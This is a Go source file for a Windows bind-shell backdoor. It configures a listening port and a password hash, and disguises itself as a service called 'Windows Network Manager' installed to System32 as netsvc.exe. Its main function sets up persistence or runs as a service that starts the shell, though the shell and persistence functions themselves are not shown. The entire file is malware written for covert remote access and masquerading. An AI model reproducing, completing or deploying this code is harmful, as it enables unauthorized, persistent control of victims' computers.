package main

import (
	"os"
	"os/user"
	"runtime"
	"path/filepath"
	"github.com/kardianos/service"
)

/* BINDSHELL CONFIG */

var port string = "49001"

//////////////////////

/* SERVICE CONFIG */

var svcName string = "NetworkManager"
var svcDesc string = "Windows Official Network Processes Manager"
var svcDisplay string = "Windows Network Manager"
var svcPasswd string = "623fa6a7a9f41b3ecb5cc245a8f16469"

var exeName string = "netsvc.exe"
var exePath string = os.Getenv("WINDIR")+"\\System32\\"+exeName

////////////////////

/* FIREWALL RULES CONFIG */

var ruleName string = "NetManager"

///////////////////////////

/* SYSTEM INFO */

var sysOs string = runtime.GOOS
var sysArch string = runtime.GOARCH
var hostname string
var binPath string
var execUser string

/////////////////

type program struct{exit chan struct{}}

func (p* program) Start(s service.Service) error{
	go p.Run()
	return nil
}

func (p* program) Stop(s service.Service) error{
	return nil
}

func (p* program) Run(){
	startBindShell()
	return
}

func getSysInfo(){
	user,err := user.Current()
	if err != nil{
		execUser = "ERROR"
	} else{
		execUser = user.Username
	}
	hostname,_ = os.Hostname()
	binPath,_ = filepath.Abs(os.Args[0])
	return
}

func main(){
	getSysInfo()
	if service.Interactive(){
		if !checkPersistence(){	
			createPersistence()
		}
	} else{
		svcConfig := &service.Config{
			Name: svcName,
		}
		svc,err := service.New(&program{},svcConfig)
		if err != nil{
			os.Exit(1)		
		}
		if err := svc.Run(); err != nil{
			os.Exit(0)
		}
	}
}
